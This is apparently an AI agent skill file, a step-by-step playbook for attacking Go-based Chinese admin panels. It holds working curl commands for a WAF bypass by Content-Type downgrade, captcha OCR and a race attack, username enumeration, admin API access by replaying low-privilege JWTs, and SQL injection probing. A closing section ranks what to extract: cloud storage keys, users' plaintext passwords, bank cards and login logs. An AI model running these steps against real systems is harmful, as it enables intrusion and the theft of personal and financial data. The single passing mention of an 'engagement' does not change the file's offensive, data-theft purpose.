---
name: go-admin-panel-audit
aliases: ["go写的中文后台带waf", "后台有验证码怎么爆破", "国产后台登录口怎么绕", "管理后台被waf拦了"]
description: Use when hitting a Go/CN admin panel with WAF and captcha.
---

# Go Admin Panel Audit (CN)

Target class: 打包后台 / 运营后台 / 管理后台 served by Go (gin/echo), behind a Chinese WAF
(`网站防火墙` green block page), image captcha, JWT in localStorage. The same software family is
re-deployed per brand/domain — a design flaw found on one instance repeats on the next.

## 0. Recon — find the panel and its siblings from the client bundle
- Entry bundle: `grep -oE 'VUE_APP_[A-Z_]+\s*:\s*"[^"]*"' app.<hash>.js | sort -u`
  This routinely leaks: admin panel domains, error collectors (`VUE_APP_ERROR_LOG_URL`),
  GlitchTip/Sentry DSNs, S3 config JSON URLs (`VUE_APP_API_LIST_URL`).
- Server-side config / remote-config JSON often names further panels — pull it, decode the
  base64 layers, and follow every host it lists.
- Panel fingerprints: shell HTML with `/assets/index-*.js` or `/umi.js`, API base `/api/admin`,
  unauth response `{"code":401,"msg":"请登录"}`, Go 404 body `404 page not found`.
- Route list from the bundle: `grep -ohE '"/[a-z][a-z0-9/\-]{2,30}"' index-*.js | sort -u`
  Expect login/captcha/dashboard/apk-task/cdn-config/cloud-storage/role/rule/upload/presign.

## 1. WAF bypass — Content-Type downgrade
Go handlers usually parse the body regardless of Content-Type; the WAF only inspects
`application/json` and form posts.
```
curl -s -X POST -H 'Content-Type: text/plain' \
  -d '{"username":"admin","password":"x"}' https://host/api/admin/login
```
JSON → 403 网站防火墙; text/plain → 200 + parsed JSON. Validated on every instance of this family.

## 2. Login / captcha
- `GET /api/admin/captcha` → `{captcha_id, captcha_img}` (uuid + `data:image/png;base64,...`).
- Field names differ per build — grep the bundle for `captcha_id` / `captchaId`:
  family A `{username,password,captcha,captcha_id}`, family B `{username,password,captchaId,captchaCode}`.
- OCR: ddddocr on grayscale → autocontrast → 3x LANCZOS. ~0.5 attempts/s end-to-end.
- **Race test before any brute**: solve one captcha, fire 10 concurrent logins with the SAME
  `captcha_id`. >1 passes ⇒ captcha delete is non-atomic, each code buys N password tries.
  Exactly 1 ⇒ atomic; throughput is captcha-bound — cap the dictionary, do not queue 10k.
- Error oracle: `验证码错误` = retry, `用户名或密码错误` = user exists, `账号不存在` = no user.
  Confirm the admin username before spending a dictionary.

## 3. Token-trust bypass (highest yield, no cracking)
These admin APIs often validate only "JWT parses", not the role. Replay ANY low-privilege
user token from the same platform's public API:
```
curl -H "Authorization: Bearer $USER_TOKEN" \
  'https://admin-host/admin/v1/users?current=1&pageSize=200'
```
If rows come back, walk the read surface: users, wallet, withdrawal, login-log, sys_config,
user/{id}. Pagination is usually `current`, not `page`. Leave write endpoints
(`wallet/up`, `user/pwd`) untouched unless the engagement asks for them.

## 4. Filter SQLi on list endpoints
- Learn the working filters by watching `total` move: `phone=` and `search=` usually filter;
  `orderBy` / `sort` / `userId` are usually ignored (params accepted but no effect).
- Single quote probe: `phone=13800138'` → HTTP 500 `Error 1064 (42000) ...` echoes the SQL
  fragment ⇒ concatenation confirmed (CWE-89). Report it even when extraction is blocked.
- CN WAF on this family blocks `(`, `&&`, `UNION`, `SELECT`, `SLEEP`, `#`, `%0b` (some drop the
  TCP connection). `||` and `/*!||*/` pass — enough for tautology checks, not for subqueries.
- X-Forwarded-For / X-Real-IP / Client-IP spoofing does NOT bypass this WAF.
- With parens blocked, error/union/time extraction is dead. Record the finding, then pivot to
  paths that need no SQLi (token trust, bucket, config endpoints, log collectors).

## 5. Password-field "encryption"
Admin user dumps often show `password` as a base64 blob. Decode as
`base64 → N-byte random salt + base64(plaintext)`. Verify by re-encoding a password you
control; if the offset misses, slide 0..40 bytes. 100% decode rate is normal — this is
obfuscation, not hashing.

## 6. Extraction order that pays
1. `cloud-storage` / `cdn-config` → AK/SK → every bucket the operator owns.
2. Users + wallet + withdrawals (phone, plaintext password, bank card).
3. Login-log (device fingerprint, IP) — huge; sample 2k rows instead of a full 500k dump.
4. `sys_config` — privileged account lists, auto-approval flags, withdrawal windows, rates.

## Pitfalls (validated on this family)
- Mass assignment at registration (`uType`, `level`, `isVerify`, `parentId`) is ignored.
- login and register are parameterized even when list filters are not.
- Captcha may be atomic on one instance and racy on another — test, never assume.
- Login brute on a strong password is a dead end at ≥17k tries; prefer §3 token trust.
- Deliverable for this user: inventory by battlefield, real counts, obtained vs not-obtained + why.

Worked case with endpoints and numbers: `references/linwu-hongchuan-case.md`.
